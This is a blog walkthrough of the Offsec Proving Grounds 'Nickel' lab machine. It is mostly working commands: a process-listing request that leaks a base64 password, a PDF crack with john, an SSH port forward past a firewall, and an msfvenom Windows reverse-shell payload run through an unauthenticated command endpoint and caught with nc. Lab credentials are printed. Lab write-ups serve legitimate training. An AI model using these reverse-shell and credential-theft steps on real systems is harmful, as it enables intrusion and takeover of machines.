---
layout: post
title: "Offsec Proving Grounds - Nickel Walkthrough"
subtitle: "Intermediate Difficulty"
date: 2025-12-12
author: "May Azcarraga"
categories: [security, penetration-testing]
tags: [offsec, proving-grounds, windows, credential-disclosure, base64, ftp, pdf-crack]
img: ":2025-12-12-nickel/Pasted-image-20251212222601.png"
image_viewer_on: true
image_lazy_loader_on: true
---

## Overview

**nickel** — Windows · Intermediate Difficulty

Attack surface: credential-disclosure, base64, ftp, pdf-crack, ssh-port-forward, rce-as-system.

**local.txt:** `proof.txt flag:`
**proof.txt:** ````powershell`

# Nickel

```powershell
hostname; whoami; Get-Content C:\Users\Administrator\Desktop\proof.txt; Get-FileHash C:\Users\Administrator\Desktop\proof.txt -Algorithm MD5; ipconfig
```

## Credentials

| User | Password | Source |
|---|---|---|
| ariah | NowiseSloopTheory139 | base64 decoded from /list-running-procs process listing |

## Vulnerabilities

| Vulnerability | Service | Impact |
|---|---|---|
| Credentials in process command line | DevTasks.exe (port 33333) | ariah creds (base64 encoded) |
| Password-protected PDF with weak password | Infrastructure.pdf via FTP | Reveals internal <http://nickel/> endpoint |
| Firewall blocks port 80 externally | Local service | Bypassed via SSH port forward |
| Unauthenticated RCE on internal API | <http://nickel/?cmd> | SYSTEM command execution |

## Attack Chain

1. Nmap → ports 21 (FTP), 22 (SSH), 8089, 33333 (DevOps Dashboard)
2. curl port 8089 → form actions POST to port 33333
3. POST `/list-running-procs` with `Content-Length: 0` → process listing leaks base64 password
4. `echo Tm93aXNlU2xvb3BUaGVvcnkxMzkK | base64 -d` → `NowiseSloopTheory139`
5. SSH as `ariah:NowiseSloopTheory139` → local.txt
6. FTP as ariah → download `Infrastructure.pdf` (password protected)
7. `pdf2john Infrastructure.pdf` → john → `ariah4168`
8. PDF reveals internal endpoint `http://nickel/?`
9. `netstat -an` from SSH shows port 80 listening but firewalled externally
10. `sudo ssh -L 80:192.168.197.99:80 ariah@192.168.197.99` → port forward
11. `curl http://localhost/?whoami` → `nt authority\system`
12. msfvenom payload → SCP upload → `curl -G 'http://localhost/?' --data-urlencode 'cmd /c ...'` → SYSTEM shell

---

# Recon

## Nmap

```bash
rustscan -a $ip -r 1-65535 --ulimit 5000 -- -A -sC -sV
```

```
PORT      STATE SERVICE
21/tcp    open  ftp
22/tcp    open  ssh
135/tcp   open  msrpc
139/tcp   open  netbios-ssn
3389/tcp  open  ms-wbt-server
8089/tcp  open  http    Microsoft-HTTPAPI/2.0 — DevOps Dashboard
33333/tcp open  http    Microsoft-HTTPAPI/2.0
```

Port 80 not visible externally — firewalled.

## DevOps Dashboard Enumeration

```bash
curl http://192.168.197.99:8089
```

Returned a form page with actions pointing to port 33333: `/list-current-deployments`, `/list-running-procs`, `/list-active-nodes`. GET requests returned errors — the API expects POST.

---

# Exploitation

## Credential Disclosure via Process Listing

```bash
curl -s -i -X POST -H 'Content-Length: 0' http://192.168.197.99:33333/list-running-procs
```

Process listing included:

```
name        : cmd.exe
commandline : cmd.exe C:\windows\system32\DevTasks.exe --deploy C:\work\dev.yaml --user ariah -p "Tm93aXNlU2xvb3BUaGVvcnkxMzkK" --server nickel-dev --protocol ssh
```

Decoded the password:

```bash
echo Tm93aXNlU2xvb3BUaGVvcnkxMzkK | base64 -d
# NowiseSloopTheory139
```

## SSH as ariah

```bash
ssh ariah@192.168.197.99
# password: NowiseSloopTheory139
```

```
ariah@NICKEL C:\Users\ariah\Desktop> dir
local.txt  (34 bytes)
```

---

# Privilege Escalation

## FTP → Infrastructure.pdf

```bash
ftp 192.168.197.99
# user: ariah / pass: NowiseSloopTheory139
ftp> bin
ftp> recv Infrastructure.pdf
```

## PDF Password Crack

```bash
pdf2john Infrastructure.pdf > pdf_hash.txt
john --wordlist=/usr/share/wordlists/rockyou.txt --format=pdf pdf_hash.txt
# ariah4168  (Infrastructure.pdf)
```

PDF contents revealed internal endpoints:

```
Temporary Command endpoint: http://nickel/?
Backup system: http://nickel-backup/backup
NAS: http://corp-nas/files
```

## SSH Port Forward — Bypass Firewall on Port 80

Port 80 confirmed listening internally:

```
# From ariah SSH session:
netstat -an | findstr ":80"
TCP    0.0.0.0:80    0.0.0.0:0    LISTENING
```

Port forward from Kali:

```bash
sudo ssh -L 80:192.168.197.99:80 ariah@192.168.197.99
```

## RCE as SYSTEM via Internal API

```bash
curl http://localhost/?whoami
# nt authority\system
```

Generated payload and uploaded via SCP:

```bash
msfvenom -p windows/x64/shell_reverse_tcp LHOST=192.168.45.X LPORT=443 -f exe > payload.exe
scp payload.exe ariah@192.168.197.99:C:\\users\\ariah\\desktop\\payload.exe
```

Set up listener:

```bash
nc -nlvp 443
```

Triggered execution:

```bash
curl -G 'http://localhost/?' --data-urlencode 'cmd /c C:\\users\\ariah\\desktop\\payload.exe'
```

```
C:\Windows\system32> whoami
nt authority\system
```

```powershell
hostname; whoami; Get-Content C:\Users\Administrator\Desktop\proof.txt
```

---

## Notes

- The `Content-Length: 0` header is required for the POST — the API returns a 411 without it.
- Port 80 is listening on all interfaces (0.0.0.0:80) but blocked by Windows Firewall externally — SSH forwarding works because the connection originates from localhost.
- The `curl -G --data-urlencode` combination URL-encodes the command properly for the API query string format.
- pdf2john is available directly on modern Kali (`pdf2john`), not just as `perl pdf2john.pl`.
